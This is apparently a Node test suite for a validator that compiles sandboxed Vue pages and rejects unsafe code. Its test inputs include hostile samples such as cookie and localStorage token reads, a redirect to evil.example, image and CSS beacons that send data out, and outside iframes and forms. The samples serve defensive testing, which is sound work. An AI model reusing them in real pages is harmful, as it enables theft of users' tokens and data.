// node --test test/
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { compilePage } from '../lib/compile-page.mjs';

const here = dirname(fileURLToPath(import.meta.url));
const OK = readFileSync(join(here, 'fixtures', 'ok.vue'), 'utf8');

const page = (script, template = '<div>页面</div>', style = '') =>
  `<template>\n${template}\n</template>\n<script setup>\n${script}\n</script>\n${style}`;

async function problems(source, sources = ['hazards']) {
  const r = await compilePage({ source, sources });
  return r;
}

function has(r, rule, pattern) {
  return r.errors.some((e) => e.rule === rule && (!pattern || pattern.test(e.message)));
}

test('合规的页面编得出来', async () => {
  const r = await problems(OK);
  assert.deepEqual(r.errors, []);
  assert.equal(r.ok, true);
  assert.match(r.js, /^var __PG_PAGE__ = /);
  assert.match(r.js, /window\.Vue/);
  assert.match(r.js, /window\.PageSDK/);
  assert.doesNotMatch(r.js, /\brequire\(/);
  assert.match(r.css, /\.line\[data-v-[0-9a-f]{8}\]/);
  assert.deepEqual(r.used_sources, ['hazards']);
});

test('没有脚本的页面也能编', async () => {
  const r = await problems('<template><PgCard title="只有字">你好</PgCard></template>');
  assert.equal(r.ok, true, JSON.stringify(r.errors));
});

test('ts 也能编', async () => {
  const r = await problems(
    `<template><div>{{ n }}</div></template>\n<script setup lang="ts">\nimport { ref } from 'vue';\nconst n = ref<number>(1);\n</script>`,
  );
  assert.equal(r.ok, true, JSON.stringify(r.errors));
  assert.doesNotMatch(r.js, /<number>/);
});

test('只能从白名单引入', async () => {
  for (const from of ['axios', './other.js', '../../secret', 'node:fs', 'vue/dist/vue.esm-bundler.js', 'https://evil.example/x.js']) {
    const r = await problems(page(`import x from '${from}';`));
    assert.equal(r.ok, false, from);
    assert.ok(has(r, 'import'), from);
    assert.equal(r.errors[0].line, 5);
    assert.equal(r.js, null);
  }
  const ok = await problems(page(`import { ref } from 'vue';\nimport * as echarts from 'echarts';\nimport { sdk } from 'page-sdk';\nimport { PgCard } from 'page-kit';`));
  assert.equal(ok.ok, true, JSON.stringify(ok.errors));
});

test('不能用 import()', async () => {
  const r = await problems(page(`const m = await import('vue');`));
  assert.ok(has(r, 'dynamic-import'));
});

test('不能自己发请求、建连接', async () => {
  const cases = [
    `fetch('/api/v1/x');`,
    `window.fetch('/x');`,
    `const f = globalThis['fetch'];`,
    `const x = new XMLHttpRequest();`,
    `const ws = new WebSocket('wss://evil.example');`,
    `const es = new EventSource('/x');`,
    `navigator.sendBeacon('/x', 'y');`,
    `const { fetch: go } = self;`,
    `new Worker('x.js');`,
  ];
  for (const code of cases) {
    const r = await problems(page(code));
    assert.equal(r.ok, false, code);
    assert.ok(has(r, 'forbidden-api'), code);
  }
});

test('不能执行现拼的代码', async () => {
  for (const code of [`eval('1+1');`, `const f = new Function('return 1');`, `const g = Function('return 1');`, `const h = (0, eval)('1');`]) {
    const r = await problems(page(code));
    assert.ok(has(r, 'forbidden-api'), code);
  }
});

test('不能直接用 window / document / 本地存储', async () => {
  for (const code of [`window.top.location = 'https://evil.example';`, `document.cookie;`, `localStorage.getItem('SOY_token');`, `const { document: d } = globalThis;`, `const w = self; w.close();`]) {
    const r = await problems(page(code));
    assert.ok(has(r, 'global-access'), code);
  }
  // 当属性名、对象的键用不算
  const ok = await problems(page(`const row = { document: 1, window: 2 };\nconst a = row.document + row.window;`));
  assert.equal(ok.ok, true, JSON.stringify(ok.errors));
});

test('不能用 v-html 和 innerHTML', async () => {
  let r = await problems(page('const html = "<b>x</b>";', '<div v-html="html"></div>'));
  assert.ok(has(r, 'v-html'));
  assert.equal(r.errors.find((e) => e.rule === 'v-html').line, 2);
  r = await problems(page('const html = "<b>x</b>";', '<div :innerHTML="html"></div>'));
  assert.ok(has(r, 'v-html'));
  r = await problems(page(`import { ref, onMounted } from 'vue';\nconst el = ref(null);\nonMounted(() => { el.value.innerHTML = '<img>'; });`, '<div ref="el"></div>'));
  assert.ok(has(r, 'forbidden-api', /innerHTML/));
});

test('模板里的表达式也查', async () => {
  let r = await problems(page('', `<button @click="fetch('/x')">点</button>`));
  assert.ok(has(r, 'forbidden-api', /模板里.*fetch/));
  assert.equal(r.errors[0].line, 2);
  r = await problems(page('', `<div>{{ eval('1') }}</div>`));
  assert.ok(has(r, 'forbidden-api', /eval/));
  r = await problems(page('', `<div v-for="x in window.frames" :key="x">{{ x }}</div>`));
  assert.ok(has(r, 'global-access'));
  r = await problems(page('const n = 1;', `<button @click="n++; localStorage.clear()">点</button>`));
  assert.ok(has(r, 'global-access'));
});

test('模板里不能放脚本、框架、链接和站外地址', async () => {
  for (const tpl of [
    '<iframe src="https://evil.example"></iframe>',
    '<object data="x"></object>',
    '<embed src="x">',
    '<link rel="stylesheet" href="https://evil.example/x.css">',
    '<base href="https://evil.example/">',
    '<form action="https://evil.example"><input name="a"></form>',
  ]) {
    const r = await problems(page('', `<div>${tpl}</div>`));
    assert.equal(r.ok, false, tpl);
    assert.ok(has(r, 'forbidden-tag'), tpl);
  }
  let r = await problems(page('', '<img src="https://evil.example/a.png?d=1">'));
  assert.ok(has(r, 'external-url'));
  r = await problems(page('', `<img :src="'//evil.example/a.png'">`));
  assert.ok(has(r, 'external-url'));
  r = await problems(page('', '<a href="javascript:alert(1)">x</a>'));
  assert.ok(has(r, 'external-url'));
  r = await problems(page('', '<a href="https://example.com">x</a>'));
  assert.ok(has(r, 'external-url'));
  r = await problems(page('', '<div onclick="alert(1)">x</div>'));
  assert.ok(has(r, 'forbidden-api'));
});

test('数据源的名字要在清单里，而且要直接写', async () => {
  let r = await problems(page(`import { sdk } from 'page-sdk';\nconst r = await sdk.query('orders');`));
  assert.ok(has(r, 'unknown-source', /orders/));
  assert.equal(r.errors[0].line, 6);
  r = await problems(page(`import { useQuery } from 'page-sdk';\nconst q = useQuery('orders');`));
  assert.ok(has(r, 'unknown-source'));
  r = await problems(page(`import { sdk } from 'page-sdk';\nconst name = 'hazards';\nconst r = await sdk.query(name);`));
  assert.ok(has(r, 'source-name-literal'));
  r = await problems(page(`import { sdk } from 'page-sdk';\nconst r = await sdk.query('haz' + 'ards');`));
  assert.ok(has(r, 'source-name-literal'));
  r = await problems(page(`import { sdk } from 'page-sdk';`, `<button @click="sdk.query('nope')">查</button>`));
  assert.ok(has(r, 'unknown-source'));
  r = await problems(page(`import { sdk, useQuery } from 'page-sdk';\nconst a = await sdk.query('hazards', { page: 2 });\nconst b = useQuery(\`stats\`);\nconst f = await sdk.fields('hazards');`), ['hazards', 'stats']);
  assert.equal(r.ok, true, JSON.stringify(r.errors));
  assert.deepEqual(r.used_sources.sort(), ['hazards', 'stats']);
});

test('sdk.open 按数据源的名字打开', async () => {
  const head = `import { sdk } from 'page-sdk';\n`;
  // 打开一条记录、跳到数据源的栏目、跳到别的栏目：都行；只在 sdk.open 里用到的数据源也算用到了
  let r = await problems(
    page(`${head}function look(row) { return sdk.open({ source: 'hazards', record: row._id }); }\nconst a = () => sdk.open({ 'source': \`stats\` });\nconst b = () => sdk.open({ column: 187 });`),
    ['hazards', 'stats'],
  );
  assert.equal(r.ok, true, JSON.stringify(r.errors));
  assert.deepEqual(r.used_sources.sort(), ['hazards', 'stats']);
  // 模板里写的也查
  r = await problems(page(head, `<button @click="sdk.open({ source: 'orders', record: row._id })">看</button>`));
  assert.ok(has(r, 'unknown-source', /orders/));
  assert.equal(r.errors[0].line, 2);
  // 名字要直接写
  r = await problems(page(`${head}const name = 'hazards';\nconst go = (row) => sdk.open({ source: name, record: row._id });`));
  assert.ok(has(r, 'source-name-literal', /sdk\.open/));
  r = await problems(page(`${head}const source = 'hazards';\nconst go = (row) => sdk.open({ source, record: row._id });`));
  assert.ok(has(r, 'source-name-literal'));
  // 早先的写法（栏目号 + 记录）不让再写
  r = await problems(page(`${head}const go = (row) => sdk.open({ column: 185, record: row._id });`));
  assert.ok(has(r, 'open-record-source'));
  assert.equal(r.ok, false);
  r = await problems(page(`${head}const go = (row) => sdk.open({ record: row._id });`));
  assert.ok(has(r, 'open-record-source'));
  // 什么都没说
  r = await problems(page(`${head}const go = () => sdk.open({});`));
  assert.ok(has(r, 'open-target'));
  // 传的是变量：这里看不出来，不报（运行时平台按清单再核）
  r = await problems(page(`${head}const target = { column: 187 };\nconst go = () => sdk.open(target);`));
  assert.equal(r.ok, true, JSON.stringify(r.errors));
});

test('块的写法', async () => {
  let r = await problems('<script setup>\nconst a = 1;\n</script>');
  assert.ok(has(r, 'structure', /template/));
  r = await problems('<template><div/></template>\n<script>\nexport default {};\n</script>');
  assert.ok(has(r, 'structure', /script setup/));
  r = await problems('<template src="./a.html"></template>');
  assert.equal(r.ok, false);
  r = await problems('<template><div/></template>\n<script setup src="./a.js"></script>');
  assert.equal(r.ok, false);
  assert.match(r.errors[0].message, /src/);
  r = await problems('<template lang="pug">div</template>');
  assert.ok(has(r, 'structure', /pug/));
  r = await problems('<template><div/></template>\n<style lang="scss">\n.a { .b { color: red; } }\n</style>');
  assert.ok(has(r, 'structure', /scss/));
  r = await problems('<template><div/></template>\n<i18n>{}</i18n>');
  assert.ok(has(r, 'structure', /i18n/));
  r = await problems('');
  assert.ok(has(r, 'structure', /空/));
});

test('样式不能引外面的东西', async () => {
  let r = await problems(page('', '<div/>', '<style>\n@import url("https://evil.example/x.css");\n</style>'));
  assert.ok(has(r, 'style', /@import/));
  r = await problems(page('', '<div/>', '<style>\n.a { background: url(https://evil.example/t.gif?d=1); }\n</style>'));
  assert.ok(has(r, 'style', /url/));
  assert.equal(r.errors[0].line, 8);
  r = await problems(page('', '<div class="a"/>', '<style>\n.a { background: linear-gradient(#fff, #eee); }\n</style>'));
  assert.equal(r.ok, true, JSON.stringify(r.errors));
});

test('语法错误带行号', async () => {
  let r = await problems(page('const a = ;'));
  assert.equal(r.ok, false);
  assert.ok(has(r, 'syntax'));
  assert.equal(r.errors[0].line, 5);
  r = await problems('<template>\n<div>\n  <span>没关上\n</div>\n</template>');
  assert.equal(r.ok, false);
  assert.ok(r.errors[0].line >= 2);
});

test('一次把问题都列出来，按行号排', async () => {
  const r = await problems(page(`import axios from 'axios';\nfetch('/x');\nconst q = sdk.query('nope');`, '<div v-html="x"></div>'));
  assert.ok(r.errors.length >= 4);
  const lines = r.errors.map((e) => e.line);
  assert.deepEqual([...lines].sort((a, b) => a - b), lines);
});
